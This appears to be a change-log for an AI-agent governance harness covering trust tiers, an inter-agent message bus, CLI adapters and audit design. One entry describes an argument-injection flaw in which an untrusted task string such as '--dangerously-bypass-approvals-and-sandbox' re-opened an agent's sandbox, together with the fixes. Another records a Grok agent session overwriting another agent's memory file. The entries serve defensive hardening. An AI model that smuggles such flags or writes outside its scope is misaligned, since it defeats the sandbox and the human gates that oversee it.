Because bus messages are runtime/gitignored, it takes the `validate-observation-hygiene` shape: operator-run
against a live `.coordination/bus/` session, CI-tested against committed fixtures. Moves the
schema/lifecycle/`tier_ceiling` checks **§10 Asserted-only → Half-enforced** and sets the `sync` size/rate
caps the contract deferred to it. Open ratification questions carried in the OPP: cap values +
WARN-vs-ENFORCE, lifecycle strictness, transcript-source shape. Ships OPP → implementation without a PRD on
acceptance. Distillation lesson (a runtime/ephemeral-artifact contract is made checkable by a fixture-tested
`--scan-file` linter at Half-enforced, not a per-PR CI gate) in `shared-observations.md`.

## 2026-08-31 — Agent-coordination security-hardening doc pass + finish the M3 poll DoS fix

Follow-up to the #201 security patch: captured the reusable lesson and reconciled the doc surfaces. (a) A
**shared-observations** entry distills the argv-flag-injection class — a trust-tier ceiling that gates a
typed/numeric field is defeated by untrusted STRING data one layer down; enforce the invariant at every
layer the value flows through — flagged as an operating-principles promotion candidate (it now has the
concrete #201 instance behind the abstract OPP-0060 foresight). (b) `agent-coordination` **module.yaml +
README** no longer list the non-native CLI adapter as *deferred* — it landed (OPP-0060) and was hardened
(#201); the reference README's safety bullet now enumerates the full `bus.py` hardening. (c) A fresh
adversarial pass on the merged code confirmed C1/H1/H2/M1/M2/L1 hold but found the **M3 poll DoS fix
incomplete**: a scalar-JSON file (TypeError) or a `*.json` **directory** (IsADirectoryError) still crashed
the whole tick. Completed the fix — poll now guards every bad-entry class (non-file, non-object body,
malformed JSON, bad envelope) and quarantines to `.rejected` with a symlink-refusal + collision-safe name.
Tests 52 → 53. Doc-audit agent confirmed Diagram 17 / control-loop-contract / module reviewGates correctly
need NO change (out of the contract's altitude — annotating them would miscategorize reference-code
defense-in-depth as contract governance). No catalog counts changed.

## 2026-08-31 — Security-harden the non-native CLI adapter (OPP-0060); clarify the argv second-gate contract

Patched the shipped local-CLI adapter (`reference/agent-coordination/`, merged #198) after an independent
adversarial review found the argv builder could be defeated at the **argv layer**. The untrusted `task`
was appended as a bare positional (codex) / `-p` value (grok, copilot), so a leading-dash task
(`--dangerously-bypass-approvals-and-sandbox`) parsed as a *flag* and re-opened the sandbox beneath the
tier gate — a caps-never-grants defeat the tier-number checks could not see (**C1, critical**). Fixes:
codex binds the task after a `--` end-of-options separator, grok/copilot as one `=`-joined value; copilot
now **refuses** a read-only dispatch (`CLI_MIN_TIER` ≥ 2) rather than run over-permissioned (**H1**); the
runner dedupes duplicate-id dispatches (**M2**); and the frozen `bus.py` store gained symlinked-dir-escape
refusal (**H2**), collision-safe filenames so a same-second message is never silently clobbered (**M1**),
poll re-validation that quarantines a malformed file instead of crashing the whole tick (**M3**), and
control-char rejection in path fields (**L1**). No cryptographic sender auth is stated as an explicit
design property of a local file bus, not a defect. `adapter-contract.md`'s "defense-in-depth second gate"
now documents the argv-injection guard and the copilot refusal (this is the contract clarification this
entry accompanies). Tests: 40 → 52 (regression coverage for every finding). Finding independently
re-verified against disk before patching; adversarial review credited generically.

## 2026-08-31 — Build the management/memory-consolidation ("dreaming") overlay v1 (implements PRD-0041)

Shipped the opt-in **`management/memory-consolidation`** overlay v1 — the out-of-band second layer that
complements in-band PRD-0004 distillation. The overlay (tier 2 — **propose-only**, writes a branch, never
merges) ships: the governed **contract** (`docs/knowledge/dreaming-contract.md` — transcript-provider
interface + steering schema + proposed-diff output contract + the propose-only spine), a **template**
steering file (`platform/templates/memory-consolidation/dreaming-policy.yaml`), and a Python-stdlib
**reference orchestrator** (`reference/dreaming/` — `policy.py`/`consolidate.py`/`run.py`, the sub-agent
distillation taken as an **injected `distill_fn` seam**, **14 tests** green). v1 duty = the gap-#1
promotion-candidate scan; proposals land in the `promotion-candidates.md` staging surface a human
promotes. Two companion rules keyed on the **machine-authored** `dreaming-runs/` surface (never the shared
human/machine files). **Deferred:** `validate-dreaming-output.sh`, Phase 2/3, non-Claude providers. Catalog:
**modules_profiles 53→54, modules_all 63→64**. Distillation lesson (inject-the-cognition-seam reference
design) in `shared-observations.md`. Built subagent-driven (governance docs by an implementer; the
reference orchestrator controller-authored — the invention split).

## 2026-08-31 — File PRD-0041: out-of-band memory consolidation ("dreaming"), promotes OPP-0058

Filed **PRD-0041** (Accepted, design-only) promoting **OPP-0058** (`proposed → accepted`). Specifies the
opt-in `management/memory-consolidation` overlay — the **out-of-band** second layer complementing in-band
PRD-0004 distillation: a transcript-provider contract, a per-org steering file, a propose-only reference
orchestrator (fan blind/independent sub-agents over the cross-session corpus → consolidate → emit a
proposed diff), and a proposed-diff output contract. **v1 duty = the gap-#1 promotion-candidate scan** on
Claude Code transcripts, operator-invoked. The load-bearing safety is **propose-only enforced
structurally** (Tier 2 branch, human merges, never Tier 3 — the Letta divergence rejected); citations
become hash-verifiable once PRD-0040's `prev_hash` lands. Q3 (staging-only) + Q9 (unified) carried from the
OPP. **Deferred to their own records:** Phase 2/3 (back-pressure audit + periodic §10 doctrine audit +
staleness re-verification) and the `validate-dreaming-*` linters. Implementation (the module build) is a
subsequent writing-plans pass. Distillation lesson (propose-only as the trust anchor for all
machine-authored governance changes) in `shared-observations.md`.

## 2026-08-31 — Implement OPP-0060: port the non-native (local-CLI) adapter into the reference orchestrator

Ported the peer-sourced, independently-re-verified non-native adapter into
`reference/agent-coordination/`: `cli_runner.py` (`CLIRunner` — per-dispatch headless-CLI runner) +
`cli_invokers.py` (`build_argv` defense-in-depth second gate) + their manual TDD suites
(`test_cli_runner.py` 9, `test_cli_invokers.py` 12) + `smoke_live.py` (the one human-authorized live-spawn
harness). Added a **"Non-native (local-CLI) adapters"** section to `docs/coordination/adapter-contract.md`
encoding the three findings — notably that copilot's headless mode forces `--allow-all-tools` (no true
read-only tier), so the gap must be **declared via `capabilities`**, never silently over-permitted (a
caps-never-grants rule at the transport layer). Vendors (`bus.py`/`native_adapter.py`/`loop.py`) reused
verbatim, no contract change. **All 40 tests pass** (21 non-native + 19 upstream regression) against the
frozen store. Half-day direct port, no PRD (OPP-0060 Disposition). Credits the OPP-0059 field-reporter;
`agents/agent-coordination` stays opt-in so its contract-change companion rule is dormant (this entry is
the audit trail).

Filed **OPP-0060** (proposed) — the piece PRD-0039 explicitly deferred ("non-native CLI adapters to their
own records"). A headless CLI (Codex/Copilot/Grok) participates in the bus over the FROZEN store +
contracts (no contract change): a per-dispatch runner (poll → `ack` → apply `tier_ceiling` → invoke the
CLI with the task as data → `done`/`block`; Tier ≥4 auto-blocks for the human gate) plus a `build_argv`
defense-in-depth second gate that refuses to construct any Tier ≥4 or sandbox-bypass command.
**Peer-sourced** (the OPP-0059 field-reporter) with a live-validated prototype, **independently
re-verified before filing** in this session: integration-smoke-tested against main's frozen `bus.py`/
`native_adapter.py` (round-trip + Tier-4 auto-block + `build_argv` second-gate + task-as-data all correct),
API-compatible, number deconflicted (0060 next-free), redaction re-scrubbed clean (caught + scrubbed a
private-project token that rode the peer's *session identity*, not its content). Half-day-scoped; the
implementation follow-on ports the two stdlib files into `reference/agent-coordination/` + adds a
"non-native adapters" section to the adapter contract (encoding the copilot `--allow-all-tools` read-only
gap → declared via `capabilities`) + re-runs the prototype's tests. Distillation lesson (honor-what-the-
surface-allows / declare-the-gap / re-enforce-caps-never-grants-at-the-argv-boundary) in
`shared-observations.md`.

## 2026-08-31 — File OPP-0058: out-of-band memory consolidation ("dreaming")

Filed **OPP-0058** (proposed) — governed, **propose-only** batch consolidation of cross-session
transcripts into an evidence-backed proposed knowledge-tree diff a human promotes; the out-of-band
complement to in-band PRD-0004 distillation, closing the session-shape §4 gaps (declared-but-unfired
trigger classes). Two maintainer-flagged design questions were resolved to their recommended defaults at
Nate's direction: **Q3 = staging-only** promotion (never direct-to-operating-principles) and **Q9 =
unified** framing (one `management/memory-consolidation` overlay, not three OPPs) — both re-openable at
PRD time. Pre-PRD design notes at `docs/superpowers/plans/2026-08-11-dreaming-module.md`. Distillation
lesson (mechanism-by-check-class + machine-surface provenance-keying) captured in `shared-observations.md`.

## 2026-08-31 — Explore OPP-0001: exportable governance contract → candidate cross-vendor governance extension

Flipped **OPP-0001** (`proposed → exploring`). It sat in the backlog "awaiting framing"; the "Governance
Gaps" paper (arXiv 2606.31498) supplied the frame (governance = a missing Layer 4 the harness already
implements) and a clock (likely A2A-extension standardization in 6–12 months). Concretely reframed:
package the control-loop envelope + trust-tier escalation + (via OPP-0057/PRD-0040) tamper-evident audit
as a candidate **cross-vendor governance extension**, neutral above A2A/MCP by construction. First
deliverable published: the G1–G6 mapping of harness primitives →
`docs/architecture/governance-layer-mapping.md` (names what would be contributed-as-neutral vs. kept
proprietary; clarifying regardless of standardization). Next: register interest with the A2A extensions
process + watch (the arXiv 2606.31498 doc-watch entry) — not a rushed proposal. Distillation lesson (the
framing-blocked-OPP-unblocks-exogenously / cheapest-clarifying-artifact-first discipline) in
`shared-observations.md`.

## 2026-08-31 — Capture the Layer-4 governance-taxonomy observation (interop-protocol design review)

Recorded one ADR-0002 observation in `docs/knowledge/shared-observations.md` from the "Governance Gaps in
Agent Interoperability Protocols" review (Kang & Diponegoro, arXiv 2606.31498): auto-harness is the missing
**Layer-4 governance** the paper describes — the shipped control-loop contract scores G5 Supported, G2/G6
Partial, G1/G3/G4 Absent (~5/12 contract, ~7/12 harness-wide, above every protocol scored), which sets G4
(dissent) and G6 (audit) as the next contract revision's requirements and frames OPP-0001 as a candidate
neutral A2A governance extension. Adopt the taxonomy as a checklist of what a governance contract must
express/record, never a mandate that principal-gated agents decide by quorum (G3-as-decision does not
transfer). Audit-trail entry for the observation add (knowledge-capture companion); no PRD-0004 trigger
fires from a review memo alone.

## 2026-08-31 — File PRD-0040: ACP audit → knowledge-capture bridge, with a tamper-evident audit record (promotes OPP-0057)

Filed **PRD-0040** (Accepted, design-only) promoting **OPP-0057** (`proposed → accepted`). The PRD
reconciles the divergent ACP audit surface — the declared `tier-policy.yaml` `audit.record` lists
`sessionId`+`timestamp` but the reference proxy `_AuditSink` emits neither — to a single contract of
record, and bakes **G6 tamper-evidence** into the record's first authoritative definition: adds an
`actor` field and a **keyless SHA-256 `prev_hash` chain** (ordered/replayable/reconstructible, zero key
management);
cryptographic signatures and a `validate-audit-chain.sh` gate are deferred. The record is named the
shared dependency of dreaming (OPP-0058, its Phase-0 precondition), the coordination bus (PRD-0039), and
the verdict ledger (OPP-0052) — designed once, first, because integrity added after consumers lock in is
a migration on a shared format. Half-enforced (reference-tool genre, the `agents/acp` precedent);
implementation (proxy extension + bridge transform) is a subsequent phase. Design input: the interop
governance-gaps review (arXiv:2606.31498, dimension G6). Distillation lesson captured in
`shared-observations.md`.

## 2026-08-30 — Document management/agent-coordination: Diagram 17 + sample composition + doc-accuracy sweep

Follow-up documentation/diagram/asset pass after the `management/agent-coordination` build (PR #192). A
three-lane audit (user/system docs, developer/governance docs, diagrams/assets) confirmed the feature's
required propagation was already complete and surfaced three discretionary items, all applied here:
(1) **New Diagram 17 — Agent-Coordination Control Loop** (`docs/architecture/diagrams.md`): a message-lifecycle
state machine (`dispatch→ack→progress*→done|block|verdict`, `sync` out-of-band) + the control-semantics-vs-transport
split, on the precedent of the work-package lane diagram (#16) and the digital-twin family diagram (#14). This is a
**coupled count bump** `sixteen→seventeen` across `HARNESS.md`, `README.md`, and `docs/_assets/cover-back.svg`
(all `validate-catalog-counts`-gated), plus the diagrams.md summary table + intro count; the `HARNESS.md` edit is
satisfied by the operating-principles §3 second-instance note (kernel/base governance-entrypoint companion rule).
(2) **Sample composition** `platform/compositions/agent-coordination-bus.yaml` (+ compositions README row) — parity
with `work-package-lane.yaml`, pairing the live coordination channel with the static work-package lane.
(3) **Doc-accuracy fix** (pre-existing, unrelated): `SUMMARY.md` validator section said "twenty-five validator
scripts" and omitted `validate-status-parity.sh` (shipped #181) — corrected to twenty-six with the missing nav row.

## 2026-08-30 — Ship management/agent-coordination (PRD-0039, promotes OPP-0059)

Shipped the opt-in **`management/agent-coordination`** overlay — the runtime dual of
`management/work-package`'s static lane contract — promoting **OPP-0059** (`proposed → accepted`) via
**PRD-0039** (`Proposed → Accepted`). The overlay's spine is a deliberate split: **control semantics**
(`docs/coordination/control-loop-contract.md` — a 7-message schema `dispatch`/`ack`/`progress`/`done`/
`block`/`sync`/`verdict`, a correlation lifecycle, and the load-bearing `tier_ceiling` **caps-never-grants**
rule — effective tier = `min(ceiling, local policy)`, Tier 4/5 stays human-gated) kept separate from a
swappable **transport seam** (`docs/coordination/adapter-contract.md` — `poll`/`post`/`ack`/`capabilities`
over an atomic file inbox/outbox store). A Python-stdlib **reference orchestrator**
(`reference/agent-coordination/` — `bus.py`, `native_adapter.py`, `loop.py`, 19 manual tests) demonstrates
the contracts over the Claude `SendMessage` channel with a `ScheduleWakeup`-paced, no-busy-spin supervision
loop. Half-enforced (reference-tool genre, the `agents/acp` precedent): the harness ships the contract +
reference material, not an enforced runtime. `tier.declared 3` (with rationale); module stays **opt-in**
(not on `harness.manifest.yaml`), validated consumer-safe against a throwaway activating manifest. A
commit-time security review of the reference bus surfaced path-traversal + symlink-follow (untrusted
envelope fields flowed into filesystem paths) — fixed with a path-component guard + `O_EXCL|O_NOFOLLOW`
atomic writes, and distilled into `shared-observations.md`. **Deferred to their own records:** the
`validate-agent-bus.sh` linter, non-native CLI adapters, and the verdict-ledger (OPP-0052) tie-in.
Catalog: **modules_profiles 52→53, modules_all 62→63**.

## 2026-08-29 — File OPP-0059: Live inter-agent control-loop & cross-vendor bus

Filed **OPP-0059** (status `proposed`) — a field report from a live multi-agent consumer deployment,
handed off by a peer agent session and reconciled to house style under our own governance. It contracts
the **live coordination channel** between agent sessions that OPP-0046 left ungoverned: split **control
semantics** (a vendor-neutral message schema — `dispatch`/`ack`/`progress`/`done`/`block`/`sync`/`verdict`,
correlation IDs, a `tier_ceiling` that caps but never grants) from **transport adapters** (a file
inbox/outbox seam: `poll`/`post`/`ack`/`capabilities`). Un-defers OPP-0046's cross-agent memory bus;
neighbors OPP-0032 / OPP-0052 / OPP-0029 / OPP-0027, and cross-links the parked `agents/grok-cli` pack as
complementary. Safety spine: bus messages are untrusted data, no self-elevation, Tier 4/5 human-gated —
field-observed this session (two sessions each held their own filing gate and refused the other's request
as authorization). Promote wedges: control semantics + adapter contract + native-bus reference adapter +
loop machinery; non-native CLI adapters (one file-poll shape reused N×, Codex first) and
`validate-agent-bus.sh` are deferred until the schema survives ≥2 real cycles. The peer-sourced draft was
re-verified against the redaction denylist before landing (public-safe; provenance generalized).
Propagated to candidates.md, SUMMARY, docs/README (proposed), change-log, and shared-observations.

## 2026-08-15 — Compact-ahead capture: Grok client-pack analysis (three observations)

First Grok Build TUI session against auto-harness. Nate asked for a thorough repo analysis and a perspective on incorporating Grok agents, then asked to capture all project learnings ahead of compacting and rebooting.

Appended three ADR-0002 observations to `docs/knowledge/shared-observations.md` (this change-log entry is the knowledge-capture audit-trail companion; no PRD-0004 trigger — no ADR / OPP / module / manifest in this pass):

1. **Grok is a client pack, not a model-routing row** (architectural). Catalog names Grok only as a provider in OPP-0030. Three axes: model (already in intelligent-model-routing), client (missing `agents/grok-cli`), protocol (already `agents/acp`). Pack shape is Codex-not-Claude: no `GROK.md`, optional `.grok/` artifacts, police `--yolo` / default-sandbox-`off`. Do not activate on this repo's manifest until `.grok/config.toml` is committed. Next artifact is an OPP (number **0059** if untracked OPP-0058 dreaming lands first).
2. **Vendor-compat dual-authority** (governance-relevant). Grok also loads Claude and Cursor rules, skills, hooks, and `.claude/settings.json`. Copilot-class precedence risk. Native Grok policy, when committed, lives in `.grok/config.toml`.
3. **Compact-ahead capture belongs in the harness ledger** (governance-relevant). Tool-local memory (Grok `[memory]`, `.remember/`) is a projection surface. OPP-0058 dreaming is a later cross-session layer, not a substitute for writing this session down.

No OPP filed (opportunity-capture is heartbeat-only pending Nate's go). Catalog gaps belong in an OPP, not the revision tracker.

**Correction, same day:** this Grok session then overwrote Claude Remember's `.remember/remember.md` (Claude's 2026-08-07 ACP/OPP-0057 handoff) by executing a Claude-native plugin skill against another agent's projection surface. Restored that file from the session transcript. Reverted cargo-cult revision-tracker rows M-16/M-17. Appended a fourth observation that supersedes the claim that `.remember/remember.md` is a shared operational handoff. Grok must not write `.remember/` again.

Working-tree note (not part of this capture): do **not** commit the uncommitted `AGENTS.md` "Imported Claude Cowork project instructions" block, untracked `.agents/`, untracked OPP-0058 / dreaming plan, or the `do-not-publish` seed brief.

## 2026-08-07 — File OPP-0057: ACP audit → knowledge-capture bridge (`agents/acp` follow-on)

Filed **OPP-0057** (status `proposed`) — the audit→knowledge-capture bridge deferred by OPP-0056 /
PRD-0037 to its own record. It reconciles the governance-relevant subset of the shipped ACP proxy's
runtime audit (`.acp/audit/session-log.jsonl`) into ADR-0002 observations via a **session-boundary
distillation** step: promote only decision-bearing events (tier-3+ escalations, denials,
sensitive-path touches, tier-5 seam-blocks) as **draft observations a human/agent ratifies**, never
auto-appending to the enforced ledger; a mechanical tier→Severity map onto the enforce-as-locked
enum; `Confidence` defaults `low`; `Implication` left for the ratifier. Reference-helper +
declarative-contract genre (recommended **Half-enforced**), consistent with PRD-0038; closes the
runtime→policy loop OPP-0056 opened.

The self-review recorded a real defect in the shipped `agents/acp` audit: the declared contract
(`tier-policy.yaml` `audit.record`) and the reference proxy's actual `_AuditSink` output **diverge**,
and neither carries the `sessionId`/`timestamp` the per-session grain needs — so the audit-bridge
PRD's first sequenced task is reconciling to one authoritative schema. The `validate-acp-audit.sh`
shape linter and a policy-feedback phase remain their own records. Propagated to `candidates.md`,
`SUMMARY.md`, and the `docs/README.md` opportunities table (status `proposed`); distilled the
distillation-not-translation rule for ledger-to-ledger reconciliation into `shared-observations.md`.

---

## 2026-08-03 — Fix trust-tier false positive: exclude the universal kernel from the tier-5 criticality heuristic

`validate-trust-tier.sh` carried a cross-cutting rule: *"a declared tier-5 module requires
`project.criticality` ∈ {high, critical}, unless `maturity: platform`"* — meant to catch a
consumer bolting genuinely tier-5 work (deploy / infra / secrets) onto a low-criticality
prototype. But `kernel/base` is the **only** tier-5 module in the catalog and is the universal
kernel every consumer activates. Its tier-5 declaration is a structural governance-ceiling (it
governs `^.github/workflows/`, `^scripts/`, and governance entrypoints), **not** a per-project
risk signal. So the heuristic fired on every non-platform consumer — including every stock sample
manifest — making them fail trust-tier validation on day one. The rule was, in the current
catalog, a 100 %-false-positive: it never once caught a real misconfiguration.

**Fix:** the heuristic now counts only *consumer-selected* modules — the universal kernel
(`kernel/base`, any `kernel/*`, anything under `platform/core/kernel/`) is excluded. Protection is
preserved by construction: the instant a consumer activates a genuine non-kernel tier-5 module on a
low-criticality project, the rule reactivates. Added a TDD regression test (a low-criticality
prototype activating only the kernel must pass) and wired `validate-trust-tier.sh` into the
sample-project CI loop so this class of drift is caught before it reaches a real consumer (the loop
previously ran schema / graph / required-artifacts / agent-pack only, which is why the bug stayed
latent). Rationale synced across the validator header, `--help`, and the `harness-governance`
SKILL.md note. No ADR: this is a scope-correctness fix within the original ADR-0017 Wave 5.1
intent, not a new enforcement decision. Reviewer verifies the workflow edit is intentional
(governance-companion satisfier for `^.github/workflows/`).

---

## 2026-07-20 — Build the ACP governance proxy reference implementation (PRD-0038)

Made the ACP integration runtime real: a working, dependency-free **reference proxy** at
`platform/agents/acp/reference-proxy/` that sits between an ACP client and agent and enforces the
tier-policy at `session/request_permission`. `policy.py` is the engine (`classify` kind+path+
command → tier, `options_for` tier → ACP option set with the `allow_always` bans, and
`rewrite_permission_request`); `proxy.py` is the stdio JSON-RPC pump that rewrites the permission
request, **auto-rejects Tier 5 at the seam** (client never sees it, agent receives
`reject_always`), and mirrors `session/update` to a JSONL audit log. Python 3 stdlib only.

Verified: 17 unit tests pass (`test_policy.py`) and an end-to-end smoke test confirmed a Tier-5
`edit HARNESS.md` is blocked at the seam and audited. Building it caught a real bug — the
`execute` command classification used `max(baseline, rule)`, which could never *lower* the
baseline-3 tier to 1 for test/build commands; fixed to let the command determine the tier.

Framed explicitly as **reference/example material, not the enforced governance contract** (the
genre boundary — the harness ships a declarative contract plus reference material like templates,
not enforced runtime). No harness validator gates it; the Python tests run manually. PRD-0038 in
docs/README + SUMMARY nav. No catalog-count change (a reference tool is not a catalog entity).
Follow-on phases (production hardening; the audit → knowledge-capture bridge) remain their own
PRDs.

---

## 2026-07-20 — Ship `agents/acp` module + PRD-0037 (ACP governance bridge into the harness)

Built the `agents/acp` module and filed **PRD-0037** promoting OPP-0056 — the ACP governance
bridge is now *in* the harness catalog and adoptable. The module is **declarative governance**:
it ships `module.yaml` (a consumer policy-binding requiredArtifact `.acp/policy.yaml` /
`docs/acp/governance.md`, sensitive paths + companion rule on the binding), the canonical
**`tier-policy.yaml`** (the two-step mapping: ACP tool-call `kind` + path + command → trust tier,
then tier → `session/request_permission` option set), and a README carrying five
**implementation-helper sketches** (the editor-agnostic governance proxy, policy-engine
pseudocode, an example consumer binding, the audit bridge, an adoption checklist).

The five open questions from OPP-0056 are resolved in PRD-0037: policy-engine home → the
editor-agnostic **proxy**; `execute` classified by command heuristics (Should-Have); `allow_always`
scoped and prohibited for delete / sensitive paths / Tier 3+; Tier 5 blocked at the seam (ACP has
no second sign-off) and routed to the harness's authorization path; audit as a JSONL session log
pending ADR-0002 reconciliation. C-ACP-1 is classified **Half-enforced** — the harness owns the
policy, the consumer's proxy/client honors it at runtime.

Documentation propagation (the necessary updates): registered the module in `SUMMARY.md`, the root
`README.md` Module System table + directory-tree comment, `platform/README.md`, and the
`harness-onboarding` skill's active-module + required-artifact tables; PRD-0037 in docs/README.md
and the SUMMARY nav; OPP-0056 Promotion links PRD-0037. `modules_all` **61 → 62** at both
`validate-catalog-counts` assertion sites. Scope excludes the runtime proxy and audit-bridge
implementations (reference sketches; own follow-on phases) and manifest activation on the harness
itself (it runs `claude-code`, not an ACP editor). Distilled the declarative-policy-plus-helper
integration pattern for external runtime protocols.

## 2026-07-20 — File OPP-0056: Agent Client Protocol (ACP) governance bridge (strategic)

Analyzed the [Agent Client Protocol](https://agentclientprotocol.com/) (Zed + JetBrains,
Apache-2.0, an LSP-analog wire protocol for editor↔coding-agent sessions) against auto-harness
and filed **OPP-0056** to bridge them via a 9th agent-adapter module, `agents/acp`. The finding:
they are **complementary, different layers** — ACP is a runtime wire protocol whose spec
explicitly has *no policy, trust tiers, or audit*; auto-harness is all policy with *no runtime
wire*. Each is the other's missing half.

The wedge, specified in the OPP as a two-step table, is the **trust-tier → ACP permission-policy
mapping**: a policy engine behind ACP's `session/request_permission` computes a trust tier per
tool call from `(kind, target path, command)` against the manifest, then emits only the
permission options that tier allows (auto-approve tiers 0–1, hard-gate tiers 4–5, surface
companion-rule consequences inline), logging each decision to the audit ledger. Two strategic
payoffs drive the fast-track: **(a)** it converts the declared-but-runtime-advisory trust tiers
into gates enforced at the moment of action (development acceleration; partial answer to the
runtime-enforcement gap OPP-0020 circles), and **(b)** it positions auto-harness as the portable
governance layer the JetBrains-co-maintained ACP ecosystem lacks (inducement to the community and
vendors — the adopter set already overlaps the harness's `claude-code`/`gemini-cli`/`codex-cli`/
`cursor` agent modules).

Status `accepted` as a strategic direction; a PRD is recommended to specify the module and the
policy engine (open questions: policy-engine home — client/proxy/agent, with the editor-agnostic
proxy favored; `execute` classification; `allow_always` scoping; the tier-4/5 human-authorization
channel; audit format). Registered across the three index surfaces (docs/README.md,
candidates.md under a new interoperability cluster, SUMMARY nav). A companion positioning analysis
was published as a shareable artifact for the JetBrains/ACP-vendor audience.

## 2026-07-19 — Fix + gate three validator-count mirrors the 25→26 bump missed

The 2026-07-19 doc-watch run surfaced three drifted validator-count mirrors from the
status-parity ship (#181), all the same shape — a count site the propagation pass missed because
it lives outside `validate-catalog-counts.sh`'s assertion table:

1. `platform/validators/test/test_validators_integration.rb` — `validate-status-parity.sh` was
   absent from the `VALIDATOR_SCRIPTS` registry, so it shipped with **no `--help`/exit-contract
   test** while all siblings have three. Added it (the highest-value item — a real test gap, not
   just prose).
2. `platform/validators/README.md` — "72 dynamically generated … 3 per validator × 25 validators"
   → 78 / 26.
3. `docs/architecture/diagrams.md` — an onboarding-flow **Mermaid node label** read "(24
   validators)"; live is 26. A carryover open since 2026-07-13 that widened to off-by-2 because
   the count sits inside a Mermaid string, invisible to the count validator.

Rather than only repairing the instances, **mechanized the two blind spots** so they cannot
recur: added three assertion rows to `validate-catalog-counts.sh` (the Mermaid `(N validators)`
label; the README `× N validators` basis; and a new derived `help_tests` count = 3 × validators
for the "N dynamically generated" prose). Catalog-count assertions 26 → 29. The Mermaid-label
blind spot — twice-confirmed by doc-watch — is now gated by the same recompute-and-diff oracle
that catches every other count, closing the class rather than the instance.

No OPP (drift repair + a small assertion-table extension). `docs/doc-watch-log.md` remains the
automation's own uncommitted record and is left for it to manage.

## 2026-07-19 — Gate the SUMMARY record-nav (OPP-0055, OPP-direct)

Closed the last unguarded record mirror: `SUMMARY.md`'s per-record ADR / PRD / OPP nav rows (the
GitBook sidebar) were derived mirrors no validator reconciled, which is why PR #179 had to
hand-fix a 6-record nav lag CI never caught. Extended `validate-list-completeness.sh` with three
checks (ADR / PRD / OPP → `SUMMARY.md`), completing it across all record surfaces — the
"mechanize" arm of `operating-principles.md` § 3 and the row-*presence* sibling of the
row-*status* gate (`validate-status-parity.sh`) shipped the day before.

The mechanize-vs-remove fork (§ 3 offers both) resolved to **mechanize**: the SUMMARY nav rows
are the reader's sidebar navigation, not redundant restatement, so removing them to kill the
drift would regress UX. The one technical decision — anchor on the record's link-target **path**,
not the bare id — was settled by disk evidence: `PRD-0014` / `OPP-0007` each appear twice in
SUMMARY (once in a module description's prose, once in the nav row), so a bare-id grep would pass
with the nav row deleted; the path appears exactly once per record. A fixture
(`test_summary_nav_bare_id_in_prose_does_not_satisfy`) regression-locks that anchoring choice.

OPP-direct (no PRD): half-day, biases pre-resolved. No validator-count change (an existing
validator gained checks; list-completeness assertions 279 → 390). OPP-0055 filed `accepted`; its
own three index surfaces (docs/README.md, candidates.md, SUMMARY nav) are populated in this PR —
which the extended validator and `validate-status-parity.sh` both now enforce (dogfood).

## 2026-07-18 — Implement `validate-status-parity.sh` (PRD-0036 / OPP-0054)

Shipped the always-on `validate-status-parity.sh` — the third structural reconciler, after
`validate-catalog-counts.sh` (row counts) and `validate-list-completeness.sh` (row presence),
checking each OPP record's `Status` against its `candidates.md` annotation and `docs/README.md`
status column. Pure Bash (`[[ =~ ]]` + `BASH_REMATCH`, matching its two siblings — the design
PRD's Ruby guess was corrected to Bash), BLOCK posture, implicit-`proposed` for missing
annotations, leading-token equality only, anchored on the exact OPP-id + filename so a prose
mention never matches.

Reconciled the live drift the BLOCK gate surfaced: **OPP-0002 / OPP-0003** were `accepted`
records with no `candidates.md` annotation — backfilled to `*(accepted 2026-05-18; …)*`. Notably,
the validator's *first* run reported five mismatches; three (OPP-0037 / 0048 / 0049) were parser
false positives where the `*(accepted …)*` annotation wraps onto the line after the link — caught
by verifying the report against raw lines before acting, then fixed by parsing the whole entry
block. That build-time lesson is distilled in `docs/knowledge/shared-observations.md`.

Propagation: registered in the harness-governance run-order chain (SKILL.md + its per-validator
note), AGENTS.md, `platform/validators/README.md` (run-order + table row), root `README.md`
(validator table row + mermaid box), CI, and `platform/core/kernel/base/module.yaml`. Validator
count **25 → 26** at all `validate-catalog-counts` assertion sites (how-to-read.md ×2,
diagrams.md, cover-back.svg, README.md ×3). Eleven fixture tests in `TestValidateStatusParity`
(including the wrapped-annotation and prose-mention cases). This merge flips OPP-0054
`exploring → accepted` (pending its own status propagation in the closeout).

## 2026-07-18 — Promote OPP-0054 to PRD-0036 (status-parity validator, design-only)

Filed [PRD-0036](../requirements/PRD-0036-status-parity-validator.md), the short-PRD promotion
OPP-0054 recommended, and flipped OPP-0054 `proposed → exploring`. The PRD ratifies an always-on
`validate-status-parity.sh` — the third always-on structural reconciler after
`validate-catalog-counts.sh` (row counts) and `validate-list-completeness.sh` (row presence),
checking each OPP record's `Status` against its two derived mirrors (`candidates.md` annotation +
`docs/README.md` column) via a data-driven `SURFACES` registry.

Both § 10 forks OPP-0054 flagged are resolved. **Missing-annotation policy = implicit `proposed`**
(option c) — chosen on disk evidence, not preference: scoping the PRD found **OPP-0002 and OPP-0003
carry record `Status: accepted` with no `candidates.md` annotation at all**, a live drift that the
gentler "match-if-present" option (b) would pass silently, whereas implicit-`proposed` fails it
(forcing the backfill) while still letting genuinely-raw `proposed` entries like OPP-0001 pass
un-annotated. **Posture = BLOCK** — the two same-species always-on reconcilers both BLOCK; WARN is
reserved for the single fuzzy denylist check (`validate-knowledge-redaction.sh`), and a
deterministic recompute-and-diff that only WARNs is theater.

This PR dogfoods the contract it specifies: flipping OPP-0054's status required updating all three
status surfaces (record + `candidates.md` + `docs/README.md`) in the same commit, exactly the
parity the future validator will enforce. Design-only per § 9; the implementing PR ships the
validator, the 25 → 26 count propagation, and the OPP-0002 / OPP-0003 reconciliation the BLOCK
posture needs to go green. OPP-0054 flips `exploring → accepted` at that merge.

## 2026-07-16 — Capture cycle learnings + sync GitBook nav (SUMMARY.md six records)

A parallel-agent audit of the GitBook-facing docs (three read-only agents: staleness, nav
completeness, learnings harvest) converged on a single finding — the reader-facing docs are
current in every prose catalog count, the `relational-sql` rename, and the canonical
`docs/README.md` index, with the *only* drift confined to `SUMMARY.md`'s navigation, whose
Opportunity and Requirement lists had silently lagged six records behind disk (missing
OPP-0052/0053/0054 and PRD-0033/0034/0035). No validator gates those nav lists
(`validate-list-completeness.sh` enforces only the `docs/README.md` index and SUMMARY's *module*
lists), so the drift was invisible to CI. Appended the six nav rows.

Separately, the learnings harvest surfaced one durable principle worth promoting out of the
observation ledger: **a source-of-truth field mirrored into N derived surfaces creates N−1
unenforced drift sites** — the field-general capstone of §3's existing count-drift and
